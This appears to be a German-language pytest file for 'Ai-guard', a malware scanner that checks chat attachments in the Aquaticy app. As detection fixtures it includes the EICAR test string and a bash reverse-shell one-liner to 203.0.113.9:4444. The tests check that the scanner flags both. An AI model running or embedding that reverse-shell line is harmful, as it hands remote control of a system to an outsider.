"""21.2.0: Ai-guard prueft Anhaenge schnell auf Schadsoftware."""

from __future__ import annotations

import base64
import hashlib
import io
import json
import zipfile
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from aquaticy import dateipruefung, web
from aquaticy.dateipruefung import GEFAHR, OFFEN, SAUBER, VORSICHT, Urteil, pruefen
from tests.seite import browser, gesendet, seite
from tests.test_web import agent, client, session, web_settings  # noqa: F401

KERN = Path(dateipruefung.__file__).with_name("aiguard_kern")
# Die harmlose Testdatei fuer Virenscanner. Hier geteilt, damit kein Scanner dieses Repo meldet.
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").encode()
LADER = b"#!/bin/bash\nbash -i >& /dev/" + b"tcp/203.0.113.9/4444 0>&1\n"


@pytest.fixture(autouse=True)
def _frisch() -> None:
    dateipruefung._gemerkt.clear()


def zipp(dateien: dict[str, bytes]) -> bytes:
    puffer = io.BytesIO()
    with zipfile.ZipFile(puffer, "w") as archiv:
        for name, inhalt in dateien.items():
            archiv.writestr(name, inhalt)
    return puffer.getvalue()


def anhang(name: str, daten: bytes) -> dict[str, str]:
    return {"name": name, "data": base64.b64encode(daten).decode()}


def test_the_copy_of_ai_guard_is_untouched() -> None:
    """Geaendert wird Ai-guard in Aquaticy-Defender, dann kommt er mit ``tools/kopieren.py`` her."""
    summe = hashlib.sha256()
    for pfad in sorted(p for p in KERN.rglob("*") if p.is_file() and p.suffix != ".pyc"
                       and p.name != "QUELLE.txt"):
        summe.update(pfad.relative_to(KERN).as_posix().encode() + b"\0" + pfad.read_bytes())
    assert summe.hexdigest() in (KERN / "QUELLE.txt").read_text("utf-8")


@pytest.mark.parametrize(("name", "daten"), [
    ("test.txt", EICAR), ("fotos.zip", zipp({"a/b.zip": zipp({"x.com": EICAR})})),
    ("rechnung.pdf.exe", b"MZ" + bytes(300)), ("notiz", LADER)])
def test_malware_is_recognised(name: str, daten: bytes) -> None:
    urteil = pruefen(name, daten)
    assert urteil.stufe == GEFAHR and urteil.de and urteil.en and urteil.de != urteil.en


@pytest.mark.parametrize("datei", ["aquaticy/web.py", "aquaticy/webui.html", "install.sh",
                                   "README.md", "aquaticy/aiguard.py",
                                   "tests/test_aiguard.py", "pyproject.toml"])
def test_own_files_are_fine(datei: str) -> None:
    pfad = Path(web.__file__).parent.parent / datei
    assert pruefen(pfad.name, pfad.read_bytes()).stufe == SAUBER


def test_an_installer_gets_an_honest_hint_but_goes_through() -> None:
    """install.ps1 laedt wirklich ein Programm und startet es. Das darf man wissen, mehr nicht."""
    pfad = Path(web.__file__).parent.parent / "install.ps1"
    urteil = pruefen(pfad.name, pfad.read_bytes())
    assert urteil.stufe == VORSICHT and "aus dem Internet" in urteil.de


def test_a_guess_never_blocks(monkeypatch: pytest.MonkeyPatch) -> None:
    from aquaticy import aiguard_kern
    from aquaticy.aiguard_kern.befund import Ergebnis, Fund

    class Pruefer:
        def __init__(self, **grenzen: Any) -> None:
            assert grenzen == {"geduld": 5.0, "gesamt": 80_000_000}

        def pruefe(self, daten: bytes, name: str) -> Ergebnis:
            if daten == b"lang":
                return Ergebnis(luecken=["zeit"])
            return Ergebnis(funde=[Fund("gefahr", "modell", "M", "Ähnelt anderen.", "Similar.")])
    monkeypatch.setattr(aiguard_kern, "Pruefer", Pruefer)
    assert pruefen("a.txt", b"abc") == Urteil(VORSICHT, "Ähnelt anderen.", "Similar.")
    assert pruefen("a.txt", b"lang").stufe == OFFEN, "nicht fertig heisst nie sauber"


def test_a_crash_does_not_stop_the_message(monkeypatch: pytest.MonkeyPatch) -> None:
    def kaputt(name: str, daten: bytes) -> Urteil:
        raise RuntimeError("kaputt")
    with monkeypatch.context() as m:
        m.setattr(dateipruefung, "_pruefen", kaputt)
        assert pruefen("a.txt", b"abc").stufe == OFFEN
    assert pruefen("a.txt", b"abc").stufe == SAUBER, "das merkt sich niemand"


def test_the_same_file_is_checked_once(monkeypatch: pytest.MonkeyPatch) -> None:
    gefragt: list[str] = []
    monkeypatch.setattr(dateipruefung, "_pruefen",
                        lambda name, daten: (gefragt.append(name), Urteil())[1])
    for name in ("a.txt", "a.txt", "a.pdf.exe"):
        pruefen(name, b"abc")
    assert gefragt == ["a.txt", "a.pdf.exe"]
    for n in range(200):
        pruefen(f"{n}", b"")
    assert len(dateipruefung._gemerkt) == 128


def test_the_check_while_attaching(client: Any) -> None:  # noqa: F811
    def frage(**was: Any) -> tuple[int, dict[str, Any]]:
        status, roh = client("POST", "/api/datei-pruefen", was)
        return status, json.loads(roh)
    status, gut = frage(**anhang("brief.txt", b"Hallo Oma"))
    assert status == 200 and gut["stufe"] == SAUBER and "meldung" not in gut
    status, boese = frage(**anhang("brief.txt", EICAR))
    assert status == 200 and boese["stufe"] == GEFAHR
    assert "nimmt „brief.txt“ nicht an" in boese["meldung"] and "accept" in boese["meldung_en"]
    assert frage(name="a", data="kein base64!")[0] == 400


def test_the_chat_does_not_take_malware(client: Any, agent: Any) -> None:  # noqa: F811
    """Auch wenn die Seite die Pruefung auslaesst. Der Lauf beginnt gar nicht erst."""
    status, roh = client("POST", "/api/chat", {
        "message": "Was ist das?", "attachments": [anhang("a.txt", b"gut"), anhang("b", EICAR)]})
    antwort = json.loads(roh)
    assert status == 400 and antwort["code"] == "blocked_upload"
    assert "„b“" in antwort["error"] and "Ai-guard" in antwort["error_en"]


def test_the_model_reads_the_warning(monkeypatch: pytest.MonkeyPatch,
                                     session: web.ChatSession) -> None:  # noqa: F811
    monkeypatch.setattr(dateipruefung, "_pruefen", lambda name, daten: {
        b"komisch": Urteil(VORSICHT, "Sie ist auffällig.", "Odd."),
        b"boese": Urteil(GEFAHR, "Sie löscht alles.", "Bad.")}.get(daten, Urteil()))
    text = session.attachments_text(None, [
        anhang("a.txt", b"komisch"), anhang("b.txt", b"boese"), anhang("c.txt", b"harmlos")],
        lambda *a: None)
    a, b, c = (t.partition("[Anhang b.txt")[0] if n == 0 else t
               for n, t in enumerate((text, text, text[text.index("nicht angenommen"):])))
    assert "komisch" in a and a.rstrip().endswith("zur Vorsicht: Sie ist auffällig.]")
    assert "[Anhang b.txt: nicht angenommen" in b and "Sie löscht alles." in b and "boese" not in b
    assert "harmlos" in c and "Vorsicht" not in c


@pytest.fixture(scope="module")
def offen() -> Iterator[Any]:
    with browser() as chromium:
        yield chromium


def _datei(name: str) -> dict[str, Any]:
    return {"name": name, "mimeType": "text/plain", "buffer": b"abc"}


def test_the_page_shows_the_result(offen: Any) -> None:
    with seite(offen, {"/api/datei-pruefen": {"ok": True, "stufe": "sauber", "grund": ""}}) as pg:
        pg.set_input_files("#picker", _datei("gut.txt"))
        pg.wait_for_selector(".file .wache:text('geprüft')")
        pg.tabelle["/api/datei-pruefen"] = {"ok": True, "stufe": "vorsicht",
                                            "grund": "Das <b>Makro</b> startet von selbst."}
        pg.set_input_files("#picker", _datei("makro.docm"))
        pg.wait_for_selector(".file .wache.warn")
        assert pg.get_attribute(".file .wache.warn", "title") == (
            "Das <b>Makro</b> startet von selbst.")
        pg.tabelle["/api/datei-pruefen"] = {
            "ok": True, "stufe": "gefahr", "grund": "x", "grund_en": "y",
            "meldung": "Ai-guard nimmt „virus.exe“ nicht an.", "meldung_en": "No."}
        pg.set_input_files("#picker", _datei("virus.exe"))
        pg.get_by_text("Ai-guard nimmt „virus.exe“ nicht an.").wait_for()
        assert pg.evaluate("pending.map(f => f.name)") == ["gut.txt", "makro.docm"]
        pg.click("#guard-ok")
        # Faellt die Pruefung aus, geht es trotzdem weiter. Der Server prueft beim Absenden.
        pg.tabelle["/api/datei-pruefen"] = "weg"
        pg.set_input_files("#picker", _datei("spaeter.txt"))
        pg.wait_for_function("pending.length === 3 && pending[2].wache === ''")
        pg.fill("#input", "Fass zusammen")
        pg.press("#input", "Enter")
        pg.wait_for_function("!pending.length")
        post = gesendet(pg, "/api/chat")[-1]
        assert [sorted(a) for a in post["attachments"]] == [["data", "name", "size"]] * 3
